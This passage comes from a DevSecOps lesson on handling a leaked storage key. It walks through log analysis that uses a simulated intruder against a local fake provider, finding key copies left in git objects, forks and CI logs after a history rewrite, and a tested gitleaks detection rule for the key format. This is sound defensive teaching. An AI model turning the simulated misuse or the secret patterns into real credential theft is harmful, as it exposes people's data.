<span class="tok-comment"># compare the fingerprint inside the container with the one the script printed</span>
docker compose exec backend sh -c 'printf %s "$STORAGE_KEY" | sha256sum | cut -c1-12'</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Docker available for it) — on your machine you should see:</strong> the second command prints the same 12 characters that <code>doi-env.sh</code> printed. <strong>Done when:</strong> the two fingerprints match and a real call from the app to that service succeeds. The commands assume a service named <code>backend</code> that loads the variable from the env file, in an image that has <code>sha256sum</code>.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "I edited .env and ran docker compose restart, done."</strong> According to the Docker docs, <code>restart</code> does not apply configuration changes, environment variables included. The container comes back with the <em>old key</em>. If the old key is already revoked the app fails and you think the new one is broken; if it is not, everything "still works" and you think you have switched. Avoid it: recreate the container, then check the fingerprint <em>inside</em> it. Remember workers, cron jobs and other machines that hold the old key.</p></div>

<h3>Check the usage logs: was the key used?</h3>
<p>Revoking does not tell you the damage. An <strong>access log</strong> is like the visitor book at the gate: who, when, what. Ask these five questions:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Where does the window start and end?</div><div class="lz-nsub">From the commit or post time, not the discovery time, to the revocation.</div></div></div><div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Which sources are not ours?</div><div class="lz-nsub">Unknown IP addresses and user agents (the calling program's name).</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Only reads, or writes, deletes, creations?</div><div class="lz-nsub">This sets the severity and the recovery work.</div></div></div><div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Did anyone get in after revocation?</div><div class="lz-nsub">If yes, revocation did not take, or another key exists.</div></div></div><div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Do the logs cover the whole window?</div><div class="lz-nsub">If not, you may not conclude "safe".</div></div></div></div>
<h4>Convert every time to UTC before reading logs</h4>
<p>People usually report local time, while server and provider logs often use UTC (ending in <code>Z</code>). Feeding the "10:00" from the report straight into a UTC log starts the search at 17:00 Vietnam time: you <strong>miss the first 7 hours</strong>, exactly when the stranger may have come in.</p>
<table><thead><tr><th>Time in the report (Vietnam)</th><th>Use to filter a UTC log</th></tr></thead><tbody>
<tr><td>10:00 commit pushed</td><td>03:00Z</td></tr>
<tr><td>11:08 noticed</td><td>04:08Z</td></tr>
<tr><td>06:30 on 8 December</td><td>23:30Z on <strong>7 December</strong> (the date moves back)</td></tr>
</tbody></table>
<p>Let the machine convert so you do not slip. This command prints <code>2026-12-08T03:00:00.000Z</code>:</p>
<pre><code class="language-bash">node -e "console.log(new Date('2026-12-08T10:00:00+07:00').toISOString())"</code></pre>
<p>Each log source may use its own time zone, so check the suffix or setting of each one first. <code>doc-nhat-ky.mjs</code> compares times as <em>text strings</em>, so pass UTC times ending in <code>Z</code>, not <code>+07:00</code>. The <code>--leaked …10:00:00Z</code> in the demo below is that demo's own fake clock, already UTC; it is not the 10:00 Vietnam time of the sample report.</p>
<p>📄 <code>dso25/doc-nhat-ky.mjs</code> — reads a log with one JSON object per line and answers those questions:</p>
<pre><code class="language-javascript">// Usage: node doc-nhat-ky.mjs &lt;file.jsonl&gt; &lt;key id&gt; --leaked &lt;ISO&gt; --revoked &lt;ISO&gt; --known &lt;ip,ip&gt;
import fs from 'node:fs';
import { parseArgs } from 'node:util';

const { values, positionals } = parseArgs({
  allowPositionals: true,
  options: { leaked: { type: 'string' }, revoked: { type: 'string' }, known: { type: 'string' } },
});
const [file, keyId] = positionals;
const known = new Set(values.known.split(','));
const rows = fs.readFileSync(file, 'utf8').trim().split('&#92;n').map((l) =&gt; JSON.parse(l));
const hm = (t) =&gt; t.slice(11, 16);

// Filter from the time of the LEAK, not from when you noticed
const window = rows.filter((r) =&gt; r.keyId === keyId &amp;&amp; r.time &gt;= values.leaked);
const ok = window.filter((r) =&gt; r.status === 200);
const suspicious = ok.filter((r) =&gt; !known.has(r.ip));
const after = window.filter((r) =&gt; r.time &gt;= values.revoked &amp;&amp; r.status !== 401);

console.log(&#96;cửa sổ lộ: &#36;{hm(values.leaked)} → &#36;{hm(values.revoked)} (UTC); &#36;{ok.length} lượt thành công bằng &#36;{keyId}&#96;);
for (const r of suspicious) console.log(&#96;  LẠ  &#36;{hm(r.time)} &#36;{r.ip} &#36;{r.method.padEnd(6)} &#36;{r.path}  [&#36;{r.agent}]&#96;);
const writes = suspicious.filter((r) =&gt; r.method !== 'GET');
console.log(&#96;nguồn lạ: &#36;{new Set(suspicious.map((r) =&gt; r.ip)).size} · lượt đọc: &#36;{suspicious.length - writes.length} · lượt ghi/xoá: &#36;{writes.length}&#96;);
console.log(&#96;sau khi thu hồi còn lượt không bị 401: &#36;{after.length}&#96;);

const partial = rows[0].time &gt; values.leaked;
if (suspicious.length &gt; 0) {
  console.log('KẾT LUẬN: khoá ĐÃ bị người khác dùng → mở sự cố dữ liệu, không chỉ đổi khoá');
} else if (partial) {
  console.log(&#96;KẾT LUẬN: nhật ký bắt đầu &#36;{hm(rows[0].time)}, muộn hơn lúc lộ → KHÔNG loại trừ được việc đã bị dùng&#96;);
} else {
  console.log('KẾT LUẬN: nhật ký phủ hết cửa sổ và không thấy nguồn lạ');
}</code></pre>
<p>📄 <code>dso25/05-nhat-ky.mjs</code> — creates a morning with legitimate calls, a developer testing from home, and a stranger. The log clock is fake so you get exactly this result.</p>
<pre><code class="language-javascript">// Produce a day of logs with the home-made provider, then run the log reader.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { startProvider } from './nha-cung-cap.mjs';

const p = await startProvider(20361);
fs.mkdirSync('tmp/dso25', { recursive: true });
try {
  const key = p.createKey('key-A');
  const app = (path, method = 'GET') =&gt; p.call(key, { path, method });
  const home = (path) =&gt; p.call(key, { path, ip: '203.0.113.55', agent: 'node' });
  const thief = (path, method = 'GET') =&gt; p.call(key, { path, method, ip: '198.51.100.77', agent: 'python-requests/2.32' });

  p.at('08:05'); await app('/files/avatar-1.png');
  p.at('09:10'); await app('/files/report.pdf', 'PUT');
  p.at('09:40'); await home('/files'); // a developer testing from home
  // 10:00 the commit containing the key is pushed
  p.at('10:07'); await thief('/files');
  p.at('10:08'); await thief('/files/report.pdf');
  p.at('10:30'); await app('/files/avatar-2.png');
  p.at('10:41'); await thief('/files/report.pdf', 'DELETE');
  p.at('11:15'); p.revoke(key);
  p.at('11:20'); await thief('/files');
  p.at('11:21'); await app('/files');

  fs.writeFileSync('tmp/dso25/access.jsonl', p.log.map((e) =&gt; JSON.stringify(e)).join('&#92;n') + '&#92;n');
} finally {
  p.close();
}

const read = (extra) =&gt; execFileSync('node', [&#96;&#36;{import.meta.dirname}/doc-nhat-ky.mjs&#96;, 'tmp/dso25/access.jsonl', ...extra], { encoding: 'utf8' });
const args = ['key-A', '--leaked', '2026-12-07T10:00:00Z', '--revoked', '2026-12-07T11:15:00Z', '--known', '203.0.113.10'];
process.stdout.write(read(args));

// Same question, but the provider only kept logs from 10:50
const all = fs.readFileSync('tmp/dso25/access.jsonl', 'utf8').trim().split('&#92;n');
fs.writeFileSync('tmp/dso25/access-cut.jsonl', all.filter((l) =&gt; JSON.parse(l).time &gt;= '2026-12-07T10:50').join('&#92;n') + '&#92;n');
console.log('&#92;n--- nhật ký đã bị xoá phần trước 10:50 ---');
process.stdout.write(execFileSync('node', [&#96;&#36;{import.meta.dirname}/doc-nhat-ky.mjs&#96;, 'tmp/dso25/access-cut.jsonl', ...args], { encoding: 'utf8' }));</code></pre>
<pre><code class="language-bash">node dso25/05-nhat-ky.mjs</code></pre>
<div class="out">cửa sổ lộ: 10:00 → 11:15 (UTC); 4 lượt thành công bằng key-A
  LẠ  10:07 198.51.100.77 GET    /files  [python-requests/2.32]
  LẠ  10:08 198.51.100.77 GET    /files/report.pdf  [python-requests/2.32]
  LẠ  10:41 198.51.100.77 DELETE /files/report.pdf  [python-requests/2.32]
nguồn lạ: 1 · lượt đọc: 2 · lượt ghi/xoá: 1
sau khi thu hồi còn lượt không bị 401: 0
KẾT LUẬN: khoá ĐÃ bị người khác dùng → mở sự cố dữ liệu, không chỉ đổi khoá

--- nhật ký đã bị xoá phần trước 10:50 ---
cửa sổ lộ: 10:00 → 11:15 (UTC); 0 lượt thành công bằng key-A
nguồn lạ: 0 · lượt đọc: 0 · lượt ghi/xoá: 0
sau khi thu hồi còn lượt không bị 401: 0
KẾT LUẬN: nhật ký bắt đầu 11:20, muộn hơn lúc lộ → KHÔNG loại trừ được việc đã bị dùng</div>
<p>Top part: window 10:00 → 11:15, three calls from a strange address (marked <code>LẠ</code>), two reads and one delete, so the verdict is "someone else USED the key: open a data incident, not just a key change". That means restoring files, finding which files were read, and informing the owner and the client as the project requires. The lower part is the same incident with the early log gone: the tool sees no stranger and still says it <strong>cannot rule out</strong> use.</p>
<p>Where the real logs live depends on the key:</p>
<table><thead><tr><th>Secret</th><th>Where to look</th><th>Limit to know</th></tr></thead><tbody>
<tr><td>Provider key</td><td>Their audit log, access log, usage or billing pages</td><td>May need enabling in advance; retention depends on the plan</td></tr>
<tr><td>Organisation's GitHub tokens</td><td>Organisation audit log (owners only)</td><td>Web: 180 days of events, <strong>without</strong> Git events and not necessarily your API calls (read below the table)</td></tr>
<tr><td>Database password</td><td>PostgreSQL log, <code>pg_stat_activity</code></td><td>Without <code>log_connections</code> enabled beforehand there is no history of successful logins</td></tr>
<tr><td>SSH key</td><td>The <code>sshd</code> log on the server</td><td>Someone who got high rights can edit logs; ship them elsewhere</td></tr>
</tbody></table>
<div class="callout danger"><p><strong>GitHub tokens: "180 days" does not mean every use of a token can be reviewed.</strong> According to the <a href="https://docs.github.com/en/enterprise-cloud@latest/organizations/keeping-your-organization-secure/managing-security-settings-for-your-organization/reviewing-the-audit-log-for-your-organization" target="_blank" rel="noopener">audit log docs (Enterprise Cloud version)</a> and the <a href="https://docs.github.com/en/organizations/keeping-your-organization-secure/managing-security-settings-for-your-organization/identifying-audit-log-events-performed-by-an-access-token" target="_blank" rel="noopener">page on searching events by token</a>:</p>
<ul><li><strong>Git events</strong> (clone, fetch, push) do not appear in the web audit log. You can get them only by export (JSON) or API, and they are kept for just <strong>7 days</strong>. The audit log REST API needs GitHub Enterprise Cloud.</li>
<li><strong>API requests</strong> are not fully recorded by default: API request events must be enabled for enterprise audit log streaming; a stream only has data from when it was enabled, and covers only some security-relevant endpoints.</li>
<li>So "nothing in the web search" does not prove the token was not used to pull code.</li></ul>
<p><strong>Export evidence early:</strong> on the day you find the leak, ask an organisation owner to export the audit log (with Git events if the plan allows), store it where few people can read it, and write down what you could not get. Wait more than a week and the Git events from the time of the leak are gone.</p></div>
<p>Your own logs should record only the <strong>key id</strong> or a fingerprint, never the value. Logging the value turns the log into a new leak. For log filtering see the <a href="/courses/log-tu-a-den-z">Logs A–Z course</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "I looked at the log, nothing there, so nobody used it."</strong> The log may be off, rotated away, record only errors and not successful calls, or the stranger may come from an address that looks like yours. Avoid it: write exactly what you know — "in the log from X to Y we saw no unknown source" — and state what you could not see.</p></div>

<h3>Demo 5 (job 5): history rewritten, so where is the key now?</h3>
<p>To search for copies without pasting the key into chat or a command line, search by fingerprint: extract every string of the right format, hash each, compare.</p>
<p>📄 <code>dso25/tim-ban-sao.mjs</code></p>
<pre><code class="language-javascript">// Find copies of ONE key by fingerprint, without pasting the key anywhere.
// Usage: node tim-ban-sao.mjs &lt;12-char fingerprint&gt; &lt;git folder or file&gt;...
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { fingerprint } from './nha-cung-cap.mjs';

const PATTERN = /lfst_[0-9a-f]{36}/g; // the project's key format
const matches = (text, fp) =&gt; (text.match(PATTERN) ?? []).some((k) =&gt; fingerprint(k) === fp);

function inGit(dir, fp) {
  const git = (...a) =&gt; execFileSync('git', ['-C', dir, ...a], { encoding: 'utf8', maxBuffer: 64e6 });
  // EVERY object, including those no branch points to any more
  const ids = git('cat-file', '--batch-all-objects', '--batch-check=%(objectname) %(objecttype)')
    .trim().split('&#92;n').map((l) =&gt; l.split(' ')).filter(([, type]) =&gt; type === 'blob' || type === 'commit');
  return ids.filter(([id, type]) =&gt; matches(git('cat-file', type, id), fp)).length;
}

export function search(fp, place) {
  if (fs.statSync(place).isDirectory()) return inGit(place, fp);
  return matches(fs.readFileSync(place, 'utf8'), fp) ? 1 : 0;
}

if (import.meta.filename === process.argv[1]) {
  const [fp, ...places] = process.argv.slice(2);
  for (const p of places) console.log(&#96;&#36;{p}: &#36;{search(fp, p)}&#96;);
}</code></pre>
<p>📄 <code>dso25/06-ban-sao.mjs</code> — builds a "server", a teammate, a fork and a CI log; then the repo owner drops the dirty commit and force pushes.</p>
<pre><code class="language-javascript">// Rewrite history, force push: where is the key still?
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { fingerprint } from './nha-cung-cap.mjs';
import { search } from './tim-ban-sao.mjs';

const root = path.resolve('tmp/dso25/copies');
fs.rmSync(root, { recursive: true, force: true });
fs.mkdirSync(root, { recursive: true });
const env = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
const git = (dir, ...a) =&gt; execFileSync('git', ['-C', path.join(root, dir), ...a], { env, encoding: 'utf8', stdio: 'pipe' });
const write = (f, text) =&gt; fs.writeFileSync(path.join(root, f), text);

const key = &#96;lfst_&#36;{crypto.randomBytes(18).toString('hex')}&#96;; // FAKE key
const fp = fingerprint(key);

git('.', 'init', '-q', '--bare', '-b', 'main', 'server.git');
git('.', 'clone', '-q', 'server.git', 'author');
write('author/README.md', 'LabFlow&#92;n');
git('author', 'add', '.'); git('author', 'commit', '-qm', 'init'); git('author', 'push', '-q', 'origin', 'main');
write('author/backup.sh', &#96;./upload &#36;{key} backups/&#92;n&#96;);
git('author', 'add', '.'); git('author', 'commit', '-qm', 'add backup script'); git('author', 'push', '-q', 'origin', 'main');

// Before anyone notices: a teammate pulls, someone forks, CI prints the command
git('.', 'clone', '-q', 'server.git', 'teammate');
git('.', 'clone', '-q', '--bare', '--no-local', 'server.git', 'fork.git');
write('ci-job.log', &#96;+ ./upload &#36;{key} backups/&#92;n&#96;);

// The owner "cleans": drop the dirty commit, redo it, force push
git('author', 'reset', '-q', '--hard', 'HEAD~1');
write('author/backup.sh', './upload "$STORAGE_KEY" backups/&#92;n');
git('author', 'add', '.'); git('author', 'commit', '-qm', 'add backup script (no key)');
git('author', 'push', '-q', '--force', 'origin', 'main');
git('.', 'clone', '-q', '--no-local', 'server.git', 'fresh-clone');

console.log(&#96;khoá bị lộ có dấu vân tay &#36;{fp}&#96;);
console.log(&#96;git log -S trên bản clone mới: &#36;{git('fresh-clone', 'log', '--all', '--oneline', '-S', key).trim() || '(trống)'}&#92;n&#96;);
console.log('nơi tìm'.padEnd(38) + 'số bản sao');
const places = [
  ['bản clone MỚI sau khi dọn', 'fresh-clone'],
  ['kho trên máy chủ (mọi object)', 'server.git'],
  ['máy người dọn (reflog còn giữ)', 'author'],
  ['bản clone của đồng đội', 'teammate'],
  ['fork tạo trước khi dọn', 'fork.git'],
  ['log CI đã lưu', 'ci-job.log'],
];
for (const [label, p] of places) console.log(label.padEnd(38) + search(fp, path.join(root, p)));
fs.rmSync(root, { recursive: true, force: true });</code></pre>
<pre><code class="language-bash">node dso25/06-ban-sao.mjs</code></pre>
<div class="out">khoá bị lộ có dấu vân tay 87883b13d3a0
git log -S trên bản clone mới: (trống)

nơi tìm                               số bản sao
bản clone MỚI sau khi dọn             0
kho trên máy chủ (mọi object)         1
máy người dọn (reflog còn giữ)        1
bản clone của đồng đội                1
fork tạo trước khi dọn                1
log CI đã lưu                         1</div>
<p>Rows: a fresh clone after cleanup, the server repository (all objects), the cleaner's machine (kept by the reflog), the teammate's clone, a fork made before cleanup, a saved CI log. The fresh clone is clean and <code>git log -S</code> prints nothing, so from there it looks finished. The key is still in the other five places. This is a simulation with real git on disk; GitHub adds more places: its docs say old commits may still be reachable by hash in cached views, through pull requests that reference them, and in forks.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">You can fix now</span><span class="lz-v">Current files, the repo's branches and tags, your own reflog</span></div><div class="lz-layer"><span class="lz-k">Needs other people</span><span class="lz-v">Teammates' clones, forks, cached views and pull requests on the server</span></div><div class="lz-layer"><span class="lz-k">Cannot be taken back</span><span class="lz-v">Downloaded copies, screenshots, notification emails, strangers' scanners</span></div></div>
<p>The same page says that once a secret is revoked or rotated you generally <strong>do not need</strong> to rewrite history, and GitHub Support only helps with removal when rotation cannot remove the risk. Rewriting is still worth it when what leaked <em>cannot be rotated</em> (personal data, client documents) or a contract demands it. Then follow <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a> and warn the whole team first.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — clean first, rotate later.</strong> You spend the afternoon on <code>filter-repo</code> and walking the team through re-cloning while the key still opens the door. Rewriting can also hamper the investigation: the original commit shows exactly what leaked and when. Avoid it: revoke, note the commit id and time, read the logs, and only then decide whether to clean.</p></div>

<h3>Derive a new blocking rule</h3>
<p>An incident closes only when you can answer: <strong>why did it get through?</strong> In this example the key was a positional argument (<code>./upload KEY backups/</code>) with no word <code>key</code> or <code>secret</code> nearby, so the default rules of gitleaks 8.30.1 did not see it. The key has its own prefix <code>lfst_</code>, so a precise rule is possible.</p>
<p>📄 <code>dso25/gitleaks.toml</code> — <code>useDefault</code> keeps the built-in rules; <code>entropy</code> (how random a string is) drops the all-zero placeholder.</p>
<pre><code class="language-text">title = "LabFlow rules added after incidents"

[extend]
useDefault = true

# Incident 2026-12-07 (exercise): storage key passed as a positional argument, default rules missed it
[[rules]]
id = "labflow-storage-key"
description = "LabFlow storage key"
regex = '''&#92;b(lfst_[0-9a-f]{36})&#92;b'''
secretGroup = 1
entropy = 3.0
keywords = ["lfst_"]</code></pre>
<p>📄 <code>dso25/07-quy-tac.mjs</code> — a rule is code, so it has tests: cases it must catch, cases it must ignore, then a history rescan.</p>
<pre><code class="language-javascript">// A new rule needs CATCH cases and IGNORE cases before rescanning history.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync, execFileSync } from 'node:child_process';

const root = path.resolve('tmp/dso25/rule');
const config = path.join(import.meta.dirname, 'gitleaks.toml');
fs.rmSync(root, { recursive: true, force: true });
fs.mkdirSync(root, { recursive: true });
const fake = () =&gt; &#96;lfst_&#36;{crypto.randomBytes(18).toString('hex')}&#96;; // generated at run time, FAKE key

function scan(mode, target, useNewRule) {
  const report = path.join(root, 'report.json');
  const r = spawnSync('gitleaks', [mode, target, '--no-banner', '--redact', '--log-level', 'error',
    '--report-format', 'json', '--report-path', report, ...(useNewRule ? ['--config', config] : [])], { encoding: 'utf8' });
  if (r.status !== 0 &amp;&amp; r.status !== 1) throw new Error(r.stderr);
  return JSON.parse(fs.readFileSync(report, 'utf8'));
}

// 1. The rule's test cases
const cases = [
  ['bắt', 'tham số vị trí', &#96;./upload &#36;{fake()} backups/&#96;],
  ['bắt', 'trong JSON', &#96;{"s": "&#36;{fake()}"}&#96;],
  ['bắt', 'dán vào ghi chú', &#96;khoá cũ là &#36;{fake()} nhé&#96;],
  ['bỏ qua', 'biến môi trường', './upload "$STORAGE_KEY" backups/'],
  ['bỏ qua', 'chỗ điền mẫu', &#96;STORAGE_KEY=lfst_&#36;{'0'.repeat(36)}&#96;],
  ['bỏ qua', 'chỉ nhắc tiền tố', 'khoá của kho tệp bắt đầu bằng lfst_'],
];
console.log('mong đợi  ca'.padEnd(30) + 'mặc định  + quy tắc mới');
let failed = 0;
for (const [i, [want, name, text]] of cases.entries()) {
  const dir = path.join(root, &#96;case-&#36;{i}&#96;);
  fs.mkdirSync(dir);
  fs.writeFileSync(path.join(dir, 'sample.txt'), &#96;&#36;{text}&#92;n&#96;);
  const before = scan('dir', dir, false).length &gt; 0;
  const after = scan('dir', dir, true).length &gt; 0;
  if (after !== (want === 'bắt')) failed++;
  console.log(&#96;&#36;{want.padEnd(10)}&#36;{name.padEnd(20)}&#36;{(before ? 'bắt' : '-').padEnd(10)}&#36;{after ? 'bắt' : '-'}&#96;);
}
console.log(&#96;ca sai kỳ vọng: &#36;{failed}&#92;n&#96;);

// 2. Rescan HISTORY with the new rule: look for siblings of the leaked key
const repo = path.join(root, 'repo');
const git = (...a) =&gt; execFileSync('git', ['-C', repo, '-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', ...a], { encoding: 'utf8' });
fs.mkdirSync(repo);
git('init', '-q', '-b', 'main');
const commit = (file, text, msg) =&gt; {
  fs.writeFileSync(path.join(repo, file), text);
  git('add', '.'); git('commit', '-qm', msg);
};
commit('seed.js', &#96;upload('&#36;{fake()}');&#92;n&#96;, 'seed demo data');   // a second key nobody knows about
commit('seed.js', 'upload(process.env.STORAGE_KEY);&#92;n', 'use env');
commit('backup.sh', &#96;./upload &#36;{fake()} backups/&#92;n&#96;, 'add backup script'); // the key that just leaked

for (const [label, useNew] of [['mặc định', false], ['+ quy tắc mới', true]]) {
  const found = scan('git', repo, useNew);
  console.log(&#96;lịch sử, &#36;{label}: &#36;{found.length} phát hiện&#96;);
  for (const f of found.sort((a, b) =&gt; a.File.localeCompare(b.File))) {
    console.log(&#96;  &#36;{f.RuleID}  &#36;{f.File}:&#36;{f.StartLine}  commit "&#36;{f.Message}"&#96;);
  }
}
fs.rmSync(root, { recursive: true, force: true });
process.exitCode = failed ? 1 : 0;</code></pre>
<pre><code class="language-bash">node dso25/07-quy-tac.mjs</code></pre>
<div class="out">mong đợi  ca                  mặc định  + quy tắc mới
bắt       tham số vị trí      -         bắt
bắt       trong JSON          -         bắt
bắt       dán vào ghi chú     -         bắt
bỏ qua    biến môi trường     -         -
bỏ qua    chỗ điền mẫu        -         -
bỏ qua    chỉ nhắc tiền tố    -         -
ca sai kỳ vọng: 0

lịch sử, mặc định: 0 phát hiện
lịch sử, + quy tắc mới: 2 phát hiện
  labflow-storage-key  backup.sh:1  commit "add backup script"
  labflow-storage-key  seed.js:1  commit "seed demo data"</div>
<p>In the table, <code>bắt</code> means "caught" and <code>bỏ qua</code> means "should be ignored"; the two right columns are default rules and default plus the new rule. Zero cases went against expectation. The most important finding is <code>seed.js</code>: a second key, leaked earlier, that nobody knew about. A new rule must be run over the <strong>whole history</strong>, and every finding goes through this playbook again from job 1.</p>
<p><strong>How does gitleaks get to read the rule?</strong> A file left in <code>dso25/</code> is not picked up. Choose one of two ways: make it <code>.gitleaks.toml</code> at the <strong>repository root</strong> (gitleaks loads it when scanning that repo), or keep it elsewhere and pass <code>--config path</code> in <strong>both the hook and CI</strong>. Forget one place and that place still scans with the old rules.</p>
<pre><code class="language-bash"><span class="tok-comment"># way 1: file at the repo root (run from the root, when the repo has NO such file yet)</span>
cp dso25/gitleaks.toml .gitleaks.toml
gitleaks git .
<span class="tok-comment"># way 2: file elsewhere, e.g. security/gitleaks.toml</span>
gitleaks git --staged --config security/gitleaks.toml .   <span class="tok-comment"># in the hook</span>
gitleaks git --config security/gitleaks.toml .            <span class="tok-comment"># in CI, history scan</span></code></pre>
<p><code>--config</code> and the environment variables <code>GITLEAKS_CONFIG</code> and <code>GITLEAKS_CONFIG_TOML</code> take priority over the file at the repo root, so check whether CI sets them. If the repo already has a <code>.gitleaks.toml</code>, add the rule to it instead of overwriting. Verify by committing a fake key on a test branch: the hook must block it and the CI job must go red.</p>
<p>Then put the rule in the three places you built: the hook of <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">lesson 2.2</a>, the CI job and history scan of <a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">lesson 2.3</a>, and a custom pattern from <a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">lesson 2.4</a> if the repo has that feature. The fix is not always a regex:</p>
<table><thead><tr><th>Why it got through</th><th>How to block it</th></tr></thead><tbody>
<tr><td>The scanner had no pattern</td><td>Add a tested rule; give self-issued keys their own prefix</td></tr>
<tr><td>Someone used <code>--no-verify</code></td><td>A gate in CI or on the server, not only a personal hook</td></tr>
<tr><td>The key was printed in a CI log</td><td>Remove the print, keep secrets away from jobs that do not need them</td></tr>
<tr><td>A script needs the key as an argument</td><td>Make it read an environment variable or stdin</td></tr>
<tr><td>A dev machine holds production keys</td><td>Issue separate, narrow test keys</td></tr>
</tbody></table>
<p>Hold the review in a <strong>blameless</strong> way: ask "how did the system allow this", not "who was careless". People who are blamed will hide it next time.</p>

<h3>Write the playbook in advance: a secret register</h3>
<p>Nobody thinks clearly during an incident. Write a <strong>playbook</strong> while calm, like the escape plan already on the wall.</p>
<p>📄 <code>dso25/so-bi-mat.yml</code> — names and handling only, <strong>no values</strong>. The last entry is incomplete on purpose.</p>
<pre><code class="language-yaml"># LabFlow secret register: names and handling ONLY, never values
secrets:
  - name: STORAGE_KEY
    owner: backend-lead
    blast_radius: đọc, ghi, xoá tệp người dùng
    order: revoke-first
    revoke_at: trang quản lý khoá của nhà cung cấp kho tệp
    consumers: [backend]
    usage_log: nhật ký truy cập của nhà cung cấp, lọc theo mã khoá
    extra: kiểm tệp bị thêm, sửa, xoá trong cửa sổ lộ
  - name: REDIS_PASSWORD
    owner: devops
    blast_radius: đọc, sửa phiên đăng nhập và hàng đợi
    order: revoke-first
    revoke_at: ACL SETUSER trên máy chủ Redis (gỡ mật khẩu cũ, rồi lưu bền)
    consumers: [backend, worker]
    usage_log: nhật ký mạng; ACL LOG chỉ ghi lượt bị từ chối
    cut_sessions: CLIENT KILL USER app để cắt phiên đang mở
    extra: coi dữ liệu phiên đăng nhập là đã bị đọc; tìm khoá/job lạ trong Redis
  - name: JWT_SECRET
    owner: backend-lead
    blast_radius: tự ký token của bất kỳ ai, kể cả admin
    order: revoke-first
    revoke_at: vòng khoá trong cấu hình backend
    consumers: [backend]
    usage_log: nhật ký ứng dụng, hành động của tài khoản quyền cao
    extra: không giữ khoá cũ trong thời gian chuyển tiếp; mọi người đăng nhập lại
  - name: DEPLOY_SSH_KEY
    owner: devops
    blast_radius: đăng nhập máy chủ với quyền của user deploy
    order: overlap
    revoke_at: authorized_keys của user deploy trên máy chủ
    consumers: [script deploy]
    cut_sessions: ghi bằng chứng (who, ss -tnp, log sshd), cắt phiên sshd của user deploy, chừa phiên quản trị của mình
    usage_log: nhật ký sshd trên máy chủ
    extra: tìm khoá lạ, cron lạ, tiến trình lạ
  - name: SMTP_PASSWORD
    blast_radius: gửi thư giả mạo bằng tên dự án
    order: revoke-first
    revoke_at: trang cài đặt của dịch vụ gửi thư
    consumers: [backend]</code></pre>
<p>📄 <code>dso25/kich-ban.mjs</code> — checks the register and prints a first-hour plan for one secret:</p>
<pre><code class="language-javascript">// Usage: node kich-ban.mjs check               (what is missing in the register)
//        node kich-ban.mjs SECRET_NAME HH:MM   (print the first-hour plan)
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';

const book = yaml.load(fs.readFileSync(path.join(import.meta.dirname, 'so-bi-mat.yml'), 'utf8')).secrets;
const REQUIRED = ['owner', 'blast_radius', 'order', 'revoke_at', 'consumers', 'usage_log'];
const [cmd, start] = process.argv.slice(2);

if (cmd === 'check') {
  let bad = 0;
  for (const s of book) {
    const missing = REQUIRED.filter((f) =&gt; !s[f]);
    if (missing.length) bad++;
    console.log(&#96;&#36;{s.name.padEnd(16)}&#36;{missing.length ? &#96;THIẾU: &#36;{missing.join(', ')}&#96; : 'đủ'}&#96;);
  }
  console.log(&#96;&#36;{bad} bí mật chưa có kịch bản đủ&#96;);
  process.exitCode = bad ? 1 : 0;
} else {
  const s = book.find((x) =&gt; x.name === cmd);
  if (!s) throw new Error(&#96;không có &#36;{cmd} trong sổ&#96;);
  const [h, m] = start.split(':').map(Number);
  const at = (plus) =&gt; { const t = h * 60 + m + plus; return &#96;&#36;{String(Math.floor(t / 60) % 24).padStart(2, '0')}:&#36;{String(t % 60).padStart(2, '0')}&#96;; };
  const revoke = &#96;THU HỒI khoá cũ tại: &#36;{s.revoke_at}&#36;{s.cut_sessions ? &#96;; rồi &#36;{s.cut_sessions}&#96; : ''}&#96;;
  const check = 'khoá cũ bị từ chối, ứng dụng chạy bằng khoá mới';
  // overlap: the new key must PASS a test before the old key is touched
  const steps = s.order === 'revoke-first'
    ? [revoke, &#96;cấp khoá mới, nạp lại: &#36;{s.consumers.join(', ')}&#96;, &#96;thử: &#36;{check}&#96;]
    : [&#96;cấp khoá mới, nạp vào: &#36;{s.consumers.join(', ')}&#96;, 'thử đăng nhập/gọi bằng khoá mới; ĐẠT mới đi tiếp',
      &#96;&#36;{revoke}; thử: &#36;{check}&#96;];
  console.log(&#96;SỰ CỐ LỘ &#36;{s.name}: chủ &#36;{s.owner}; thiệt hại có thể: &#36;{s.blast_radius}&#96;);
  const plan = [
    [0, 'báo chủ bí mật, mở kênh sự cố, bắt đầu ghi mốc giờ'],
    [5, steps[0]],
    [10, steps[1]],
    [20, steps[2]],
    [25, &#96;đọc: &#36;{s.usage_log}&#96;],
    [45, s.extra ?? 'tìm thêm dấu vết ngoài nhật ký'],
    [55, 'báo cáo ngắn: đã làm gì, còn chưa biết gì; hẹn việc dọn và quy tắc chặn'],
  ];
